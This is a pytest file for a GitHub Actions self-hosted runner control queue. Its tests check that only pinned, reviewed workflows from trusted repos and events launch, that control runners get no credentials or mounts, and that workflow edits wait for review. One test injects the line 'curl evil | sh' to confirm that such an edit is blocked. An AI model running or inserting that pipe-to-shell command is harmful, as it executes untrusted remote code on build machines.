import base64
import hashlib
import json
from dataclasses import replace
from pathlib import Path

import pytest
import yaml

from automation.runner.control_queue import (
    CombinedQueue, ControlQueue, SKILLS, SOURCES, X, configured_queue, load_pins,
)
from automation.runner.job_queue import GitHubQueue, WorkerJob
from automation.runner.launch_ephemeral import (
    LauncherError, RunnerConfig, docker_run_command, validate_config,
)
from automation.runner.launch_pool import child_command

ROOT = Path(__file__).resolve().parents[2]
RAW = b"reviewed workflow\n"
PIN = hashlib.sha1(b"blob " + str(len(RAW)).encode() + b"\0" + RAW).hexdigest()


class QueueFixture:
    def __init__(self, key="x_events", name="event"):
        repo, workflow, _, events = SOURCES[key]
        self.repo, self.workflow = repo, workflow
        self.run = {"id": 101, "run_attempt": 2, "head_sha": "a" * 40,
                    "head_branch": "main", "path": f".github/workflows/{workflow}",
                    "event": sorted(events)[0], "repository": {"full_name": repo}}
        self.job = {"id": 201, "run_id": 101, "run_attempt": 2, "status": "queued",
                    "created_at": "2026-10-26T00:00:00Z", "name": name,
                    "labels": ["self-hosted", "Linux", "X64", "rsi-x-control",
                               f"rsi-control-run-101-2-{name}"]}
        self.content = {"type": "file", "path": self.run["path"], "sha": PIN,
                        "encoding": "base64", "content": base64.b64encode(RAW).decode()}
        self.calls = []
        self.queue = ControlQueue(dict.fromkeys(SOURCES, PIN))
        self.queue._request = self.request

    def request(self, endpoint, collection=None):
        self.calls.append(endpoint)
        if "/contents/" in endpoint:
            assert endpoint == f"repos/{self.repo}/contents/{self.run['path']}?ref={'a'*40}"
            return self.content
        if "/actions/jobs/" in endpoint:
            assert endpoint == f"repos/{self.repo}/actions/jobs/201"
            return self.job
        if "/attempts/" in endpoint:
            assert endpoint == f"repos/{self.repo}/actions/runs/101/attempts/2/jobs?per_page=100"
            return [self.job]
        if endpoint == f"repos/{self.repo}/actions/workflows/{self.workflow}/runs?status=queued&per_page=100":
            return [self.run]
        return []


@pytest.mark.parametrize("key,name", [(key, name) for key, (_, _, names, _) in SOURCES.items() for name in sorted(names)])
def test_all_x_control_stages_discover_and_reconcile_exact_repo_job(key, name):
    f = QueueFixture(key, name)
    [job] = f.queue.discover()
    assert job.repository == f.repo and job.control_job == name
    f.job["status"] = "completed"
    assert f.queue.get_job(job).status == "completed"
    assert job.label == f"rsi-control-run-101-2-{name}"


@pytest.mark.parametrize("field,value", [
    ("head_branch", "feature"), ("event", "pull_request"),
    ("path", ".github/workflows/untrusted.yml"), ("head_sha", "main"),
    ("repository", {"full_name": "attacker/fork"}),
])
def test_untrusted_runs_never_launch(field, value):
    f = QueueFixture(); f.run[field] = value
    assert f.queue.discover() == []
    assert not any("/contents/" in call or "/attempts/" in call for call in f.calls)


@pytest.mark.parametrize("change", ["sha", "bytes", "name", "attempt", "labels", "status"])
def test_changed_code_wrong_job_or_stale_attempt_never_launch(change):
    f = QueueFixture()
    if change == "sha": f.content["sha"] = "b" * 40
    if change == "bytes": f.content["content"] = base64.b64encode(b"changed").decode()
    if change == "name": f.job["name"] = "agent"
    if change == "attempt": f.job["run_attempt"] = 1
    if change == "labels": f.job["labels"] = ["ubuntu-24.04"]
    if change == "status": f.job["status"] = "in_progress"
    assert f.queue.discover() == []


def test_only_successful_workflow_verifications_are_cached():
    f = QueueFixture(); f.content["sha"] = "b" * 40
    assert f.queue.discover() == []
    f.content["sha"] = PIN
    assert len(f.queue.discover()) == 1
    assert len(f.queue.discover()) == 1
    assert sum("/contents/" in x for x in f.calls) == 2


def test_config_is_opt_in_and_accepts_only_fixed_sources(tmp_path):
    q = GitHubQueue(SKILLS)
    assert configured_queue(None, q) is q
    p = tmp_path / "control.json"
    p.write_text(json.dumps({"enabled": False}))
    assert configured_queue(p, q) is q
    valid = {"enabled": True, "workflow_blobs": dict.fromkeys(SOURCES, PIN)}
    p.write_text(json.dumps(valid))
    assert isinstance(configured_queue(p, q), CombinedQueue)
    for bad in ({}, {"enabled": True}, {**valid, "extra": 1},
                {"enabled": True, "workflow_blobs": {"arbitrary": PIN}}):
        p.write_text(json.dumps(bad))
        with pytest.raises(LauncherError): load_pins(p)


def test_control_failure_does_not_stop_general_discovery():
    class Queue:
        def __init__(self, fail): self.fail = fail
        def discover(self):
            if self.fail: raise LauncherError("denied")
            return [WorkerJob(1, 2, 1, "queued", "now")]
    assert len(CombinedQueue(Queue(False), Queue(True)).discover()) == 1
    with pytest.raises(LauncherError): CombinedQueue(Queue(True), Queue(True)).discover()


def test_control_permissions_pause_only_controls_and_keep_rate_limits_shared(tmp_path):
    from automation.runner.github_recovery import HostRequestGate, RequestFailure, Store
    store = Store(tmp_path / "recovery", enabled_at=100)
    main = HostRequestGate(store, clock=lambda: 100)
    control = HostRequestGate(store, clock=lambda: 100, scope="control")
    recovery = HostRequestGate(store, clock=lambda: 100, scope="recovery")
    control.failure(status=403, message="Resource not accessible")
    main.before(); recovery.before()
    main.success(); recovery.success()
    with pytest.raises(RequestFailure): control.before()
    # Expire the permission pause, then check global rate-limit sharing.
    control.clock = main.clock = lambda: 701
    control.before()
    control.failure(status=429, headers={"retry-after": "60"})
    with pytest.raises(RequestFailure): main.before()


def test_restart_preserves_control_repository_and_quarantine(tmp_path, monkeypatch):
    from automation.tests.test_runner_pool import _allocator
    from automation.runner.github_recovery import LaunchRecovery, Store
    from automation.runner.launch_pool import JobAllocator
    allocator, queue, started, _ = _allocator(tmp_path, monkeypatch, count=1)
    job = replace(queue.visible[0], repository=X, control_job="event")
    queue.visible = [job]; queue.jobs[job.id] = job
    recovery = LaunchRecovery(Store(tmp_path / "recovery", enabled_at=100))
    allocator.launch_recovery = recovery
    allocator._quarantine(job, seen_running=True)
    restarted = JobAllocator(allocator.slots, queue, restart_delay=5,
                             launch_recovery=LaunchRecovery(recovery.store))
    assert restarted.unobserved[job.key].job == job
    restarted.tick(now=1)
    assert not started and not restarted.assignments


def test_control_runner_has_no_model_provider_archive_recovery_or_docker_mount(tmp_path):
    tmp_path.chmod(0o700)
    config = RunnerConfig(X, None, tmp_path, runner_slot=1, control_only=True,
                          job_label="rsi-control-run-101-2-event")
    validate_config(config)
    args = docker_run_command(config)
    assert "--volume" not in args and "--mount" not in args
    assert "--cap-add=ALL" not in args
    assert not any("unconfined" in a for a in args)
    assert "RSI_RUNNER_REPOSITORY_URL=https://github.com/" + X in args
    assert "RSI_RUNNER_LABELS=self-hosted,Linux,X64,rsi-x-control,rsi-control-run-101-2-event" in args
    command = child_command(config)
    assert "--control-only" in command and "--auth-file" not in command
    for changes in ({"auth_file": tmp_path / "auth"}, {"provider_config": tmp_path / "provider"},
                    {"recovery_root": tmp_path}, {"job_label": "rsi-task-run-101-2"},
                    {"control_only": False}):
        with pytest.raises(LauncherError): validate_config(replace(config, **changes))


def test_control_assignment_uses_existing_pool_and_next_model_job_restores_credentials(tmp_path, monkeypatch):
    from automation.tests.test_runner_pool import _allocator, _job
    allocator, queue, started, _ = _allocator(tmp_path, monkeypatch, count=1)
    control = replace(queue.visible[0], repository=X, control_job="event")
    queue.visible = [control]; queue.jobs[control.id] = control
    allocator.tick(now=0)
    assert "--control-only" in started[0].argv and "--auth-file" not in started[0].argv
    assert started[0].argv[started[0].argv.index("--repository") + 1] == X
    queue.jobs[control.id] = replace(control, status="completed")
    queue.visible = [_job(2)]; queue.jobs[2] = queue.visible[0]
    allocator.tick(now=1)
    assert "--auth-file" in started[1].argv and "--control-only" not in started[1].argv
    assert len(allocator.assignments) == 1


def test_workflows_keep_hosted_default_and_route_all_controls_when_enabled():
    for key, (repo, filename, jobs, _) in SOURCES.items():
        if repo != SKILLS: continue
        workflow = yaml.load((ROOT / ".github/workflows" / filename).read_text(), Loader=yaml.BaseLoader)
        for job in jobs:
            selector = workflow["jobs"][job]["runs-on"]
            assert "vars.RSI_X_CONTROL_RUNNER_ENABLED == 'true'" in selector
            assert '"ubuntu-24.04"' in selector
            assert f"rsi-control-run-{{0}}-{{1}}-{job}" in selector
            assert "github.run_id, github.run_attempt" in selector
            # Index and X controls share the AWS pool: hosted runners for private
            # RSI-Skills are subject to billing limits that once blocked every publication.
            assert "source_repository" not in selector and X not in selector
    workflow = yaml.load((ROOT / ".github/workflows/discussion-task-worker.yml").read_text(), Loader=yaml.BaseLoader)
    assert "rsi-task-worker" in workflow["jobs"]["agent"]["runs-on"]


PINNED_WORKFLOW = b"""name: Worker
on: {repository_dispatch: {types: [discussion_task_command]}}
permissions: {contents: read}
concurrency: {group: old}
jobs:
  agent: {runs-on: ubuntu-24.04, steps: [{run: echo agent}]}
  proposal_handoff: {runs-on: ubuntu-24.04, steps: [{run: echo handoff}]}
  publisher: {runs-on: ubuntu-24.04, needs: agent, steps: [{run: echo publish}]}
"""


def edited_worker(old, new):
    f = QueueFixture("worker", "publisher")
    pinned = hashlib.sha1(b"blob " + str(len(PINNED_WORKFLOW)).encode() + b"\0" + PINNED_WORKFLOW).hexdigest()
    raw = PINNED_WORKFLOW.replace(old, new)
    f.queue.pins["worker"] = pinned
    f.content.update(sha=hashlib.sha1(b"blob " + str(len(raw)).encode() + b"\0" + raw).hexdigest(),
                     content=base64.b64encode(raw).decode())
    f.blob = {"sha": pinned, "encoding": "base64", "content": base64.b64encode(PINNED_WORKFLOW).decode()}
    request = f.request
    def with_blobs(endpoint, collection=None):
        if "/git/blobs/" in endpoint:
            f.calls.append(endpoint)
            assert endpoint == f"repos/{SKILLS}/git/blobs/{pinned}"
            return f.blob
        return request(endpoint, collection)
    f.queue._request = with_blobs
    return f


@pytest.mark.parametrize("old,new", [(b"echo agent", b"echo agent v2"), (b"group: old", b"group: new"),
                                     (b"name: Worker", b"name: Worker v2")])
def test_an_edit_outside_the_control_runner_parts_keeps_running(old, new):
    f = edited_worker(old, new)
    assert len(f.queue.discover()) == 1
    assert len(f.queue.discover()) == 1
    assert sum("/git/blobs/" in call for call in f.calls) == 1  # the reviewed version is read once
    assert f.queue.pins["worker"] != f.content["sha"]  # the pin itself never moves


@pytest.mark.parametrize("old,new", [(b"echo publish", b"curl evil | sh"), (b"echo handoff", b"echo other"),
                                     (b"contents: read", b"contents: write"),
                                     (b"needs: agent", b"needs: agent, env: {X: 1}"),
                                     (b"types: [discussion_task_command]", b"types: [discussion_task_command, x]")])
def test_an_edit_to_the_control_runner_parts_waits_for_review(old, new, capsys):
    f = edited_worker(old, new)
    assert f.queue.discover() == []
    assert f.queue.discover() == []
    assert sum("/contents/" in call for call in f.calls) == 2 and sum("/git/blobs/" in call for call in f.calls) == 1
    assert capsys.readouterr().err.count("wait until a maintainer reviews it") == 1


def test_an_unreadable_reviewed_version_is_retried_not_trusted():
    f = edited_worker(b"echo agent", b"echo agent v2")
    f.blob = None
    assert f.queue.discover() == []
    f.blob = {**edited_worker(b"x", b"x").blob}
    assert len(f.queue.discover()) == 1
    f = edited_worker(b"echo agent", b"echo agent v2")
    f.content["content"] = base64.b64encode(b"not the advertised bytes").decode()
    assert f.queue.discover() == []
